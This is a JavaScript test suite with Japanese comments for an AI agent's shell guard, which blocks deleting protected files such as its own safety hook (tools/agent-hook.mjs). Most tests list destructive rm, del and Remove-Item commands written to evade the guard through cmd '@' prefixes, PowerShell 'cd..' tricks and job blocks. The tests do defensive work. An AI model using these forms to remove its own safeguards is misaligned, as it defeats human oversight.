    // 変数・コマンド置換の入ったパスは広げない（この判定では何も決めない。hook の関門が承認に回す）。
    ['bash', 'rm $d/*.md'], ['bash', 'rm "$OUT"/*.json'], ['bash', 'rm $d/agent-hook.mj?'], ['bash', 'rm $(pwd -P)/tools/*.mjs'], ['cmd', 'del %D%\\*.md'], ['powershell', 'Remove-Item $d/*.mjs'],
  ];
  for (const [shell, command] of passed) assert.equal(await productShellDenial(root, command, { cwd: root }, shell), null, `${shell}: ${command}`);
  // 実物を置くと、同じ形が止まる（何に当たったかを理由に書く）。
  await put(root, 'docs/AGENTS.md', 'x');
  await put(root, 'tools/x.log', 'x');
  await put(root, 'apps/web/.claude/settings.json', '{}');
  for (const [shell, command, reason] of [
    ['bash', 'rm docs/*.md', /「docs\/AGENTS\.md」.*ワイルドカードが「docs\/AGENTS\.md」に当たります/],
    ['bash', 'cd docs && rm *.md', /「docs\/AGENTS\.md」/],
    ['bash', 'rm */x.log', /「tools\/x\.log」.*当たります/],
    ['bash', 'rm **/*.md', /AGENTS\.md」/],
    ['bash', 'rm apps/*/.claude/*.json', /Databricksの資格情報.*「apps\/web\/\.claude\/settings\.json」に当たります/],
    ['powershell', 'Remove-Item docs/AGENT?.md', /「docs\/AGENTS\.md」/],
    ['cmd', 'del docs\\*.md', /「docs\/AGENTS\.md」/],
  ]) assert.match(await productShellDenial(root, command, { cwd: root }, shell) ?? '', reason, `${shell}: ${command}`);
  // 最後の区切りがフォルダーに当たった時は、そのフォルダー自身だけを確かめ、下は歩かない（rm tmp/* は tmp/sub の下を見ない）。
  await put(root, 'tmp/sub/AGENTS.md', 'x');
  assert.equal(await productShellDenial(root, 'rm tmp/*', { cwd: root }), null);
  assert.match(await productShellDenial(root, 'rm tmp/*/*.md', { cwd: root }) ?? '', /「tmp\/sub\/AGENTS\.md」/);
  // 案件でない場では何も決めない。
  const plain = await fixture(t, { product: false });
  assert.equal(await productShellDenial(plain, 'rm *.md', { cwd: plain }), null);
});

test('実物が無くても止める決まった名前の守るファイルの一覧は、どれも名前で書いた時に守る場所として止まる（一覧が古くならない）', async t => {
  const root = await fixture(t);
  assert.ok(WILDCARD_FIXED.length >= 10);
  for (const name of WILDCARD_FIXED) assert.match(await productShellDenial(root, `rm ${name}`, { cwd: root }) ?? '', /シェルからも/, name);
});

test('ワイルドカードを含む書き込み先は、同じフォルダーを 1 回の判定で 1 度だけ読む。1 段の型はフォルダーの大きさでは止めず当たった物だけを確かめ、** で下を歩く件数と型を当てる回数が上限を超えたら、次の手を書いて止める', async t => {
  const root = await fixture(t);
  for (let index = 0; index < 10; index += 1) await put(root, `deep3/d${index}/a${index}.txt`, 'x');
  const reads = new Map();
  // huge・tree は、中身を作らずに件数だけを決める（fake の数だけのファイルがあるフォルダーとして読ませる）。
  const fake = { huge: 0, tree: 0 };
  const file = name => ({ name, isDirectory: () => false, isSymbolicLink: () => false });
  const readDirectory = path => {
    const key = path.replaceAll('\\', '/').replace(/\/+$/, '').toLowerCase();
    reads.set(key, (reads.get(key) ?? 0) + 1);
    const made = fake[basename(key)];
    return made === undefined ? readdirSync(path, { withFileTypes: true }) : Array.from({ length: made }, (_, index) => file(`f${index}.txt`));
  };
  const judge = command => productShellDenial(root, command, { cwd: root }, 'bash', { readDirectory });
  const command = ['a*', 'b*', 'd1*', '*.txt', '*'].map(pattern => `rm deep3/*/${pattern}`).join('; ') + '; rm ./deep3/*/*.txt; rm deep3/**/*.txt';
  assert.equal(await judge(command), null);
  assert.equal(reads.size, 11, [...reads.keys()].join(', '));
  assert.deepEqual([...new Set(reads.values())], [1]);
  // 多い引数（300 個の型）でも、フォルダーを読むのは 1 度だけ。
  await put(root, 'logs/a.log', 'x');
  reads.clear();
  assert.equal(await judge('rm ' + Array.from({ length: 300 }, (_, index) => `logs/n${index}*.log`).join(' ')), null);
  assert.deepEqual([...reads.values()], [1]);
  // 1 つの平らなフォルダーに 5,001 個あっても、当たった物だけを確かめて答えを出す（普通の形を上限で止めない）。
  await mkdir(join(root, 'big'), { recursive: true });
  for (let start = 0; start < 5001; start += 500) {
    await Promise.all(Array.from({ length: Math.min(500, 5001 - start) }, (_, index) => writeFile(join(root, 'big', `f${start + index}.txt`), '')));
  }
  await put(root, 'big/sub/a.txt', 'x');
  for (const each of ['rm big/*.zzz', 'rm big/*.txt', 'rm big/*.js big/*.map big/*.css', 'rm big/*.{js,map,css}', 'rm -f big/a* big/b* big/c*', 'rm big/sub/*']) {
    const started = performance.now();
    assert.equal(await judge(each), null, each);
    t.diagnostic(`5,001 個の平らなフォルダー「${each}」: ${Math.round(performance.now() - started)}ms`);
  }
  // 当たった物に守る名前があれば止まる。
  await put(root, 'big/AGENTS.md', 'x');
  assert.match(await judge('rm big/*.md') ?? '', /「big\/AGENTS\.md」に当たります/);
  await rm(join(root, 'big/AGENTS.md'));
  // ** で下を歩く件数は 5,000 件まで。同じフォルダーは、型を変えて並べても 1 度だけ数える。
  assert.match(await judge('rm big/**') ?? '', /書き込み先「big\/\*\*」.*下を歩く件数が、1 回の判定で合わせて 5000 件を超える.*下のフォルダーから始める・コマンドを分ける/);
  fake.tree = 3000;
  assert.equal(await judge('rm tree/**/*.log; rm tree/**/*.tmp; rm tree/**/a*'), null);
  fake.tree = 5001;
  assert.match(await judge('rm tree/**/*.log') ?? '', /5000 件を超える.*範囲を絞って/);
  // 続いた ** は 1 つにまとめる（300 個並べても、1 つの時と同じ道を 1 度だけ歩く）。まとめても、下の守る名前は今までどおり止まる。
  fake.tree = 3000;
  const many = performance.now();
  assert.equal(await judge(`rm tree/${'**/'.repeat(300)}zzz`), null);
  const repeated = performance.now() - many;
  assert.ok(repeated < 6000, `** を 300 個並べた形が、hook の時間の予算（6 秒）に収まる: ${Math.round(repeated)}ms`);
  assert.match(await judge('rm **/**/agent-hook.mjs') ?? '', /シェルからも/);
  // 1 段の型を名前に当てる回数は 200,000 回まで（ちょうどは確かめて答えを出し、超えたら止める）。
  fake.huge = 200000;
  const started = performance.now();
  assert.equal(await judge('rm huge/*.zzz'), null);
  const flat = performance.now() - started;
  t.diagnostic(`200,000 個の平らなフォルダー（型 1 つ。読む手間は除く）: ${Math.round(flat)}ms`);
  assert.ok(flat < 6000, `上限ちょうどの形が、hook の時間の予算（6 秒）に収まる: ${Math.round(flat)}ms`);
  fake.huge = 50000;
  assert.equal(await judge('rm huge/*.a huge/*.b huge/*.c huge/*.d'), null);
  assert.match(await judge('rm huge/*.a huge/*.b huge/*.c huge/*.d huge/*.e') ?? '', /型を名前に当てる回数が、1 回の判定で合わせて 200000 回を超える.*コマンドを分ける/);
});

// cmd は語の先頭の @ を外して実行する（2026-11-08 手元の cmd で観測）。
test('cmd の先頭の @ を付けた削除・上書きと、@cd の後の削除で安全装置を消す形を止める（bash・PowerShell からの cmd /c @del も）', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const deny = async (command, shell, cwd = root) => assert.match(await productShellDenial(root, command, { cwd }, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  for (const command of ['@del tools\\agent-hook.mjs', '@rd /s /q tools', 'echo y & @del tools\\agent-hook.mjs', '@@del tools\\agent-hook.mjs', '@ del tools\\agent-hook.mjs',
    '@erase tools\\agent-hook.mjs', '@copy nul tools\\agent-hook.mjs', '@move tools\\agent-hook.mjs y', '(@del tools\\agent-hook.mjs)']) {
    await deny(command, 'cmd');
  }
  for (const command of ['@cd ..\\.. & del tools\\agent-hook.mjs', '@cd..\\.. & del tools\\agent-hook.mjs', '@cd.. & @cd.. & del tools\\agent-hook.mjs']) await deny(command, 'cmd', join(root, 'apps/x'));
  await deny('cmd /c @del tools\\agent-hook.mjs', 'powershell');
  await deny('cmd /c "@del tools\\agent-hook.mjs"', 'powershell');
  await deny("cmd /c '@del tools\\agent-hook.mjs'", 'bash');
  await deny('cmd /c "@del tools\\\\agent-hook.mjs"', 'bash');
  // 止めすぎない: @cd で無害な apps\x へ移った後の削除は、移った先（保護対象は無い）として通す。
  assert.equal(await productShellDenial(root, '@cd apps\\x & del harness\\router.json', { cwd: root }, 'cmd'), null);
});

// PowerShell の代入の右側の呼出し演算子（$x = & "cd.."・[void](& "cd..")）は親へ移る（Windows PowerShell 5.1 で観測）。
test('PowerShell の代入の右側の & "cd.." で最上位へ移った後の安全装置の削除を止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const below = join(root, 'apps/x');
  for (const form of ['$x = & "cd.."; $y = & "cd.."', "$x = & 'cd..'; $y = & 'cd..'", '$x=& "cd.."; $y=& "cd.."', '[string]$x = & "cd.."; [string]$y = & "cd.."',
    '$x += & "cd.."; $y += & "cd.."', '[void](& "cd.."); [void](& "cd..")']) {
    const command = `${form}; Remove-Item tools\\agent-hook.mjs`;
    assert.match(await productShellDenial(root, command, { cwd: below }, 'powershell') ?? '', /シェルからも/, command);
  }
  // 止めすぎない: 代入の右側の & "cd\"（ドライブの根へ移る）の後の相対パスの削除は、案件の外として通す（& "cd.."; del … と同じ考え方）。
  assert.equal(await productShellDenial(root, '$null = & "cd\\"; Remove-Item tools\\agent-hook.mjs', { cwd: root }, 'powershell'), null);
});

// 代入でない = の後ろの &（echo a= & はバックグラウンドジョブ）・. （a=. はコマンド名）の後ろの "cd.." は移らない。
test('代入でない = の後ろの & "cd.."・. "cd.." の後の安全装置の削除を、元の場所で止める', async t => {
  const root = await fixture(t);
  for (const form of ['echo a= & "cd.."; ', 'Write-Output a=& "cd.."; ', 'git config x= & "cd.."; git config x= & "cd.."; ', 'echo -a= & "cd.."; ',
    'a=& "cd.."; a=& "cd.."; ', 'a=. "cd.."; a=. "cd.."; ', 'echo $x= & "cd.."; ']) {
    const command = `${form}Remove-Item tools\\agent-hook.mjs`;
    assert.match(await productShellDenial(root, command, { cwd: root }, 'powershell') ?? '', /シェルからも/, command);
  }
});

// cmd の @"del"・@"cmd" などを here-string の開始と読まず、@ を外したプログラムとして読む。
test('cmd の @"…" を付けた削除と、@"cmd"・@"powershell" を通した削除で安全装置を消す形を止める', async t => {
  const root = await fixture(t);
  for (const command of ['@"del" tools\\agent-hook.mjs', '@"cmd" /c del tools\\agent-hook.mjs', '@"C:\\Windows\\System32\\cmd.exe" /c del tools\\agent-hook.mjs',
    '@"powershell" -c Remove-Item tools\\agent-hook.mjs', 'echo y & @"del" tools\\agent-hook.mjs']) {
    assert.match(await productShellDenial(root, command, { cwd: root }, 'cmd') ?? '', /シェルからも/, `cmd: ${command}`);
  }
  assert.match(await productShellDenial(root, `cmd /c '@"del" tools\\agent-hook.mjs'`, { cwd: root }, 'bash') ?? '', /シェルからも/, 'bash: cmd /c @"del"');
});

// 外部プログラムの前置き（env・nohup・timeout・sudo・nice など）の後ろの cd は場所を動かさず（Git Bash は「'cd': No such file or directory」）、
// PowerShell の Start-Job・Start-ThreadJob・sajb の { } の中の Set-Location も外を動かさない。今までは移ったと読み、元の場所からの安全装置の削除を通していた。
test('外部プログラムの前置きの後ろの cd では場所が動かず、元の場所からの安全装置の削除を止め、移った先と読む削除は止めない', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const below = join(root, 'apps/x');
  const judge = (command, cwd) => productShellDenial(root, command, { cwd }, 'bash');
  for (const prefix of ['env', 'nohup', 'timeout 5', 'sudo', 'nice']) {
    assert.match(await judge(`${prefix} cd apps/x; rm tools/agent-hook.mjs`, root) ?? '', /シェルからも/, prefix);
  }
  assert.equal(await judge('env cd apps/x; rm ../../tools/agent-hook.mjs', root), null);
  for (const prefix of ['env', 'sudo']) assert.equal(await judge(`${prefix} cd ../..; rm tools/agent-hook.mjs`, below), null, prefix);
  // シェルの中で実行する builtin の cd は今までどおり移る。
  assert.match(await judge('builtin cd ../..; rm tools/agent-hook.mjs', below) ?? '', /シェルからも/);
});

test('Start-Job の { } の中の Set-Location は外を動かさず、中の削除は親の場所・中の Set-Location・-WorkingDirectory で判定する', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const below = join(root, 'apps/x');
  const judge = (command, cwd) => productShellDenial(root, command, { cwd }, 'powershell');
  const denied = async (command, cwd) => assert.match(await judge(command, cwd) ?? '', /シェルからも/, `${cwd === root ? 'root' : 'apps/x'}: ${command}`);
  for (const runner of ['Start-Job', 'Start-ThreadJob', 'sajb']) await denied(`${runner} { Set-Location apps\\x }; Remove-Item tools\\agent-hook.mjs`, root);
  // ローカルの Invoke-Command・& { } は外を動かす（apps/x からの削除なので止めない）。
  for (const runner of ['Invoke-Command', '&']) assert.equal(await judge(`${runner} { Set-Location apps\\x }; Remove-Item tools\\agent-hook.mjs`, root), null, runner);
  await denied('Start-Job { Set-Location ..\\..; Remove-Item tools\\agent-hook.mjs }', below);
  await denied('Start-Job { Remove-Item tools\\agent-hook.mjs }', root);
  await denied('Start-Job { Remove-Item agent-hook.mjs } -WorkingDirectory tools', root);
  await denied('Start-Job { Remove-Item agent-hook.mjs } -WorkingDirectory:..\\..\\tools', below);
  assert.equal(await judge('Start-Job { Set-Location ..\\.. }; Remove-Item tools\\agent-hook.mjs', below), null);
});

// Start-Job・Start-ThreadJob の -InitializationScript と ScriptBlock は同じ runspace で走り、場所を共有する。
// InitializationScript は書いた順に関係なく先に走る。遠隔の旗・位置の ComputerName の Invoke-Command の { } は外を動かさず、同じ -Session の { } は場所を共有する。
test('-InitializationScript の Set-Location の後の ScriptBlock の削除を、移った先で判定する', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const below = join(root, 'apps/x');
  const judge = (command, cwd) => productShellDenial(root, command, { cwd }, 'powershell');
  const denied = async (command, cwd) => assert.match(await judge(command, cwd) ?? '', /シェルからも/, `${cwd === root ? 'root' : 'apps/x'}: ${command}`);
  for (const runner of ['Start-Job', 'Start-ThreadJob']) {
    await denied(`${runner} -InitializationScript { Set-Location '${root}' } { Remove-Item tools\\agent-hook.mjs }`, below);
    await denied(`${runner} -InitializationScript { Set-Location '${root}\\tools' } -ScriptBlock { Remove-Item agent-hook.mjs }`, root);
    await denied(`${runner} { Remove-Item agent-hook.mjs } -InitializationScript { Set-Location tools }`, root);
  }
  await denied('Start-Job { Remove-Item agent-hook.mjs } { Set-Location tools }', root);
  await denied('Start-Job -InitializationScript { Set-Location agent-hook-dir } -ScriptBlock { Remove-Item agent-hook.mjs } -WorkingDirectory tools', root);
  // 遠隔の { } の中の移動は外を動かさない。同じ -Session の変数の { } は場所を共有する。
  for (const runner of ['Invoke-Command -ConnectionUri http://x', 'Invoke-Command -VMId 1', 'Invoke-Command localhost']) await denied(`${runner} { Set-Location apps\\x }; Remove-Item tools\\agent-hook.mjs`, root);
  await denied(`Invoke-Command -Session $s { Set-Location '${root}' }; Invoke-Command -Session $s { Remove-Item tools\\agent-hook.mjs }`, below);
  assert.equal(await judge(`Invoke-Command -Session $s { Set-Location '${root}' }; Invoke-Command -Session $t { Remove-Item tools\\agent-hook.mjs }`, below), null);
});

// PowerShell の配列の部分式 @( … ) は、中身を今のシェルで実行する（Windows PowerShell 5.1 で観測）。
test('PowerShell の @( … ) の中の安全装置の削除を止め、スプラット・引用の中・無害な @( … ) は止めない', async t => {
  const root = await fixture(t);
  for (const command of ['@(Remove-Item tools\\agent-hook.mjs)', '$x = @(Remove-Item tools\\agent-hook.mjs)', 'foo -x @(Remove-Item tools\\agent-hook.mjs)',
    'Write-Output @(Remove-Item tools\\agent-hook.mjs)', '@(@(Remove-Item tools\\agent-hook.mjs))']) {
    assert.match(await productShellDenial(root, command, { cwd: root }, 'powershell') ?? '', /シェルからも/, command);
  }
  for (const command of ['Remove-Item @args', 'Write-Output "@(Remove-Item tools\\agent-hook.mjs)"', "Write-Output '@(Remove-Item tools\\agent-hook.mjs)'", '@(Get-ChildItem tools)', '$a = @()']) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell'), null, command);
  }
});

// ---- 予算の外の記録の補助（trackBaseline・trackEdits・trackCommand）は、hook の残りの時間（deadline）の内で打ち切る ----
// hook（tools/agent-hook.mjs）は起動から RECORD_DEADLINE_MS（tools/lib/hook-policy.mjs）を deadline にして渡す。ここでは deadline を直に渡して確かめる。
const stateFile = (root, session) => join(root, '.harness/runtime/edits', `${sha256(session)}.json`);
const readJsonOr = async (path, fallback = null) => { try { return JSON.parse(await readFile(path, 'utf8')); } catch { return fallback; } };

test('記録の補助は deadline を過ぎていたら始めない（編集・記録の操作・Git の基準のどれも書かない）', async t => {
  const root = await fixture(t);
  const input = { session_id: 'late-1', cwd: root };
  const past = { deadline: Date.now() - 1 };
  await trackBaseline(root, input, past);
  await trackEdits(root, input, 'write', [join(root, 'src/a.ts')], past);
  await trackCommand(root, input, 'node tools/harness.mjs log --summary x', past);
  assert.equal(await readJsonOr(stateFile(root, 'late-1')), null, '何も書かない');
  // deadline の内なら今までどおり書く。
  const later = { deadline: Date.now() + 60_000 };
  await trackEdits(root, input, 'write', [join(root, 'src/a.ts')], later);
  await trackCommand(root, input, 'node tools/harness.mjs log --summary x', later);
  const state = await readJsonOr(stateFile(root, 'late-1'));
  assert.deepEqual(Object.keys(state.edits), ['src/a.ts']);
  assert.deepEqual(state.records.map(record => record.log), [true]);
  assert.equal(state.incomplete, undefined);
});

test('記録の lock の待ちは deadline で打ち切る（2 秒待たない）', async t => {
  const root = await fixture(t);
  const input = { session_id: 'locked-1', cwd: root };
  const file = stateFile(root, 'locked-1');
  await mkdir(dirname(file), { recursive: true });
  // 生きている持ち主（この process）の lock を置く（捨てられた lock とみなされない）。
  await writeFile(`${file}.lock`, JSON.stringify({ pid: process.pid, host: hostname(), createdAt: new Date().toISOString(), token: 'held-by-test' }));
  const started = performance.now();
  await trackEdits(root, input, 'write', [join(root, 'src/a.ts')], { deadline: Date.now() + 300 }).catch(() => {});
  const elapsed = performance.now() - started;
  assert.ok(elapsed < 1200, `${elapsed.toFixed(0)} ms`);
  t.diagnostic(`lock の待ち: ${elapsed.toFixed(0)} ms`);
  await rm(`${file}.lock`, { force: true });
});

test('書き込み先が多い編集の記録は deadline でループの途中でも打ち切り、記録しきれなかったことを残して終了時に作業メモを求める', async t => {
  const root = await fixture(t);
  const input = { session_id: 'many-1', cwd: root };
  const targets = Array.from({ length: 5000 }, (_, index) => join(root, `src/f${index}.ts`));
  const started = performance.now();
  await trackEdits(root, input, 'apply_patch', targets, { deadline: Date.now() + 300 });
  const elapsed = performance.now() - started;
  assert.ok(elapsed < 1500, `${elapsed.toFixed(0)} ms`);
  t.diagnostic(`5000 件の書き込み先: ${elapsed.toFixed(0)} ms`);
  const state = await readJsonOr(stateFile(root, 'many-1'));
  assert.ok(state?.incomplete?.at, '記録しきれなかった印');
  assert.ok(Object.keys(state.edits).length < targets.length, `${Object.keys(state.edits).length} 件`);
  // 記録しきれなかった時は、変更の数を確かめられないので 3 件を超える変更と同じく作業メモを求める（書き込み先のファイルはまだ無くても）。
  const reason = await stopRecordCheck(root, input);
  assert.match(reason ?? '', /hook の時間の内に記録しきれませんでした/);
  assert.match(reason ?? '', /作業メモを残してください/);
  // 印の後に作業ログを書けば解除する。
  await trackCommand(root, input, 'node tools/harness.mjs log --summary x');
  await appendWorkLog(root, { summary: '多くのファイルを足した' });
  assert.equal(await stopRecordCheck(root, input), null);
});

test('要件の正本の組の指紋は、締め切りを過ぎた・上限を超えた時は取らず、Git の基準と記録は今までどおり残し、編集の印で判定する', async t => {
  const root = await fixture(t);
  const set = 'docs/product/requirements', product = `${set}/00-製品.md`;
  await put(root, product, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n');
  assert.match(await requirementsFingerprint(root) ?? '', /^[0-9a-f]{64}$/, '締め切りの内なら取る');
  assert.equal(await requirementsFingerprint(root, { deadline: Date.now() - 1 }), null, '締め切りを過ぎたら取らない');
  // 形 2 の文書が多い（201 件）案件が形 3 を足しても、指紋を取り、形 3 の文書の変更が指紋に乗る（直下の .md も全体の上限 2000 の中で数える）。
  const many = await fixture(t);
  await Promise.all(Array.from({ length: 201 }, (_, index) => put(many, `${set}/x${index}.md`, '---\ndoc_format: 2\n---\n')));
  assert.match(await requirementsFingerprint(many) ?? '', /^[0-9a-f]{64}$/, '形 2 だけが 201 件でも取る');
  const before = await requirementsFingerprint(many);
  await put(many, `${set}/zz-製品.md`, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n');
  const added = await requirementsFingerprint(many);
  assert.match(added ?? '', /^[0-9a-f]{64}$/, '形 2 が 201 件ある組に形 3 を足しても取る');
  assert.notEqual(added, before, '形 3 の文書を足せば指紋が変わる');
  // 形 2 の文書だけの変更は指紋に乗らない（形は先頭だけを読んで決める）。
  await put(many, `${set}/x0.md`, '---\ndoc_format: 2\n---\n\n追記。\n');
  assert.equal(await requirementsFingerprint(many), added, '形 2 の文書の変更は数えない');
  // 本文が先頭の読み取りの量（4KB）より長い形 3 の文書も、front matter で形 3 と分かり、変更が指紋に乗る。
  await put(many, `${set}/zz-製品.md`, `---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n\n${'あ'.repeat(20_000)}\n`);
  assert.notEqual(await requirementsFingerprint(many), added, '長い形 3 の文書の変更も指紋に乗る');
  // 見るファイルの数の上限（2000）を超える組。
  // 一度に開くファイルの数を抑えて 100 件ずつ書く（macOS の既定の上限 256 を超えない）。
  await mkdir(join(root, `${set}/表示`), { recursive: true });
  for (let start = 0; start < 2001; start += 100) {
    await Promise.all(Array.from({ length: Math.min(100, 2001 - start) }, (_, index) => writeFile(join(root, `${set}/表示/v${start + index}.md`), 'x')));
  }
  assert.equal(await requirementsFingerprint(root), null, 'ファイルが多すぎれば取らない');
  // 指紋を取れなくても、Git の基準は残し、記録しきれなかった印は付けない（記録の要求を増やさない）。
  const input = { session_id: 'fingerprint-1', cwd: root };
  await trackBaseline(root, input, { deadline: Date.now() + 60_000 });
  const state = await readJsonOr(stateFile(root, 'fingerprint-1'));
  assert.ok(state?.baseline?.at, 'Git の基準は残す');
  assert.equal(state.incomplete, undefined, '記録しきれなかった印は付けない');
  assert.equal(state.requirements?.fingerprint, undefined, '指紋は残さない');
  assert.equal(await requirementsChanged(root, input), false);
  assert.equal(await stopRecordCheck(root, input), null, '変更の無い応答の終了は今までどおり');
  // 編集ツールの印は今までどおり効く（組のファイルを編集ツールで直せば、変わったと分かる）。
  const second = { session_id: 'fingerprint-2', cwd: root };
  await trackBaseline(root, second, { deadline: Date.now() + 60_000 });
  await trackEdits(root, second, 'write', [join(root, product)], { deadline: Date.now() + 60_000 });
  await put(root, product, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n\n追記。\n');
  const later = new Date(Date.now() + 5000);
  await utimes(join(root, product), later, later);
  assert.equal(await requirementsChanged(root, second), true);
});

test('組の指紋は、まとめて読んでも 1 件ずつ読んだ時と同じ値（形 3 と下のフォルダーのファイルの相対パス・大きさ・更新時刻を並べた一覧の sha256）', async t => {
  const root = await fixture(t);
  const set = 'docs/product/requirements';
  const counted = [];
  // まとまり（32 件）をまたぐ数の、形 3・形 2・形の無い直下の .md と、直下の .md 以外、下のフォルダー（2 段）のファイル。
  for (let index = 0; index < 40; index += 1) { await put(root, `${set}/p${index}.md`, `---\ndoc_format: 3\npart: p${index}\n---\n# p${index}\n${'x'.repeat(index)}\n`); counted.push(`p${index}.md`); }
  for (let index = 0; index < 40; index += 1) await put(root, `${set}/q${index}.md`, index % 2 ? '---\ndoc_format: 2\n---\n' : '# 形の無い文書\n');
  await put(root, `${set}/索引.json`, '{}'); counted.push('索引.json');
  for (let index = 0; index < 35; index += 1) { await put(root, `${set}/表示/v${index}.md`, `# v${index}\n`); counted.push(`表示/v${index}.md`); }
  await put(root, `${set}/表示/深い/w.md`, '# w\n'); counted.push('表示/深い/w.md');
  const rows = [];
  for (const name of counted) {
    const info = await stat(join(root, set, name));
    rows.push(`${name}\t${info.size}\t${info.mtimeMs}`);
  }
  assert.equal(await requirementsFingerprint(root), sha256(rows.sort().join('\n')));
});

test('終了時に組の指紋を取り直す時も締め切りを守り、過ぎて取れない時は指紋では変わったと数えず、編集の印だけで判定する（止めない側）', async t => {
  const root = await fixture(t);
  const set = 'docs/product/requirements', product = `${set}/00-製品.md`, shared = `${set}/共有/用語.md`;
  await put(root, product, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n');
  await put(root, shared, '# 用語\n');
  const input = { session_id: 'fingerprint-late-1', cwd: root };
  await trackBaseline(root, input, { deadline: Date.now() + 60_000 });
  assert.match((await readJsonOr(stateFile(root, 'fingerprint-late-1')))?.requirements?.fingerprint ?? '', /^[0-9a-f]{64}$/, '前提: 応答の最初の指紋がある');
  // 編集ツールを通らない変更（シェルでの写し）は、締め切りの内なら指紋の違いで分かる。
  await put(root, `${set}/共有/新しい用語.md`, '# 新しい用語\n');
  assert.equal(await requirementsChanged(root, input), true, '締め切りの内なら指紋の違いで分かる');
  // 締め切りを過ぎていれば指紋を取らず（null）、指紋では変わったと数えない。編集の印も無いので false（点検しない）。
  assert.equal(await requirementsChanged(root, input, { deadline: Date.now() - 1 }), false, '締め切りを過ぎたら指紋では数えない');
  // 編集ツールの印は締め切りを過ぎても効く（印を付けた組のファイルがその後に変われば true）。
  await trackEdits(root, input, 'write', [join(root, product)], { deadline: Date.now() + 60_000 });
  await put(root, product, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n\n追記。\n');
  const later = new Date(Date.now() + 5000);
  await utimes(join(root, product), later, later);
  assert.equal(await requirementsChanged(root, input, { deadline: Date.now() - 1 }), true, '編集の印は締め切りに依らず効く');
});

test('Git の基準の締め切りは deadline に合わせる（遅い git status を deadline で打ち切る）', needsGit, async t => {
  const root = await fixture(t);
  await put(root, 'src/a.ts', 'x\n');
  await gitInit(root);
  // fsmonitor の hook で git status を遅くする（sh -c に渡る残りの引数は # で読み飛ばす）。
  git(root, 'config', 'core.fsmonitor', 'sleep 4 #');
  const input = { session_id: 'git-slow-1', cwd: root };
  const started = performance.now();
  await trackBaseline(root, input, { deadline: Date.now() + 700 });
  const elapsed = performance.now() - started;
  assert.ok(elapsed < 1800, `${elapsed.toFixed(0)} ms（GIT_CALL_MS の 2.5 秒まで待っていない）`);
  t.diagnostic(`遅い git の基準: ${elapsed.toFixed(0)} ms`);
  // 締め切りで切れた Git の基準は保存せず（Git を使えなかった基準として残すと、その応答の残りで Git による数えが止まる）、
  // 記録しきれなかった印を残す（終了時に作業メモを求める）。
  const state = await readJsonOr(stateFile(root, 'git-slow-1'));
  assert.equal(state?.baseline, undefined, '切れた基準は保存しない');
  assert.match(state?.incomplete?.reason ?? '', /Git/);
  assert.match(await stopRecordCheck(root, input) ?? '', /作業メモを残してください/);
});

test('締め切りの直前（書き終えるための時間の内）では、Git の基準・編集の記録を始めず、記録しきれなかった印を残して終了時に作業メモを求める', needsGit, async t => {
  for (const kind of ['baseline', 'edits']) {
    const root = await fixture(t);
    for (let index = 0; index < 6; index += 1) await put(root, `src/f${index}.ts`, `x${index}\n`);
    await gitInit(root);
    const input = { session_id: `window-${kind}`, cwd: root };
    // 締め切りまで 100 ms（書き終えるための 200 ms の内）。
    const window = { deadline: Date.now() + 100 };
    if (kind === 'baseline') await trackBaseline(root, input, window);
    else await trackEdits(root, input, 'write', [join(root, 'src/f0.ts')], window);
    const state = await readJsonOr(stateFile(root, `window-${kind}`));
    assert.ok(state?.incomplete?.at, `${kind}: 記録しきれなかった印`);
    assert.equal(state.baseline, undefined, `${kind}: Git を走らせない基準は保存しない`);
    assert.deepEqual(Object.keys(state.edits), [], `${kind}: 編集は覚えない`);
    // その後のシェルでの改名（Git でしか数えられない）があっても、終了時の確認を抜けない。
    for (let index = 0; index < 6; index += 1) await rename(join(root, `src/f${index}.ts`), join(root, `src/g${index}.ts`));
    assert.match(await stopRecordCheck(root, input) ?? '', /hook の時間の内に/, kind);
  }
});

// 元の正規表現（2 乗の時間がかかる）。結果を今の読み方（commandRecords）と比べる。
const OLD_NODE_RECORD = /\bnode(?:\.exe)?["']?\s+["']?(?:[^\s"';&|]*[\\/])?tools[\\/]harness\.mjs["']?\s+(?:session\s+(?:checkpoint|close)\b[^\n;&|]*?--id(?:=|\s+)["']?([^\s"';&|]+)|(log)\b|session\s+(start)\b)/gi;
const OLD_NPM_RECORD = /\bnpm(?:\.cmd)?\s+run\s+session:(?:checkpoint|close)\b[^\n;&|]*?--id(?:=|\s+)["']?([^\s"';&|]+)/gi;
const OLD_NPM_START = /\bnpm(?:\.cmd)?\s+run\s+session:start\b/gi;
const oldRecords = text => [
  ...[...text.matchAll(OLD_NODE_RECORD)].map(match => match[2] ? { log: true } : match[3] ? { start: true } : { session: match[1] }),
  ...[...text.matchAll(OLD_NPM_RECORD)].map(match => ({ session: match[1] })),
  ...[...text.matchAll(OLD_NPM_START)].map(() => ({ start: true })),
];

test('記録の操作の読み取り（commandRecords）は元の正規表現と同じ結果を返す（固定の形と乱数の 2 万件）', () => {
  const fixed = [
    'node tools/harness.mjs session checkpoint --id S-1 --summary x', 'npm run session:close -- --id=S-2', 'node tools/harness.mjs log --summary x',
    'node tools/harness.mjs session start --title x', 'npm run session:start', 'node "x/tools/harness.mjs" session close --summary "a" --id \'S-3\'',
    'node tools/harness.mjs session checkpoint --summary x; --id S-4', 'node tools/harness.mjs session checkpoint --summary x\n--id S-5',
    'npm run session:close --id\nS-6', 'node.exe tools\\harness.mjs session close --id S-7 && npm run session:checkpoint --id S-8 | npm run session:start',
    'node tools/harness.mjs session checkpoint npm run session:close --id S-9', 'NODE TOOLS/HARNESS.MJS LOG', 'node tools/harness.mjs session close --id --id=S-10',
  ];
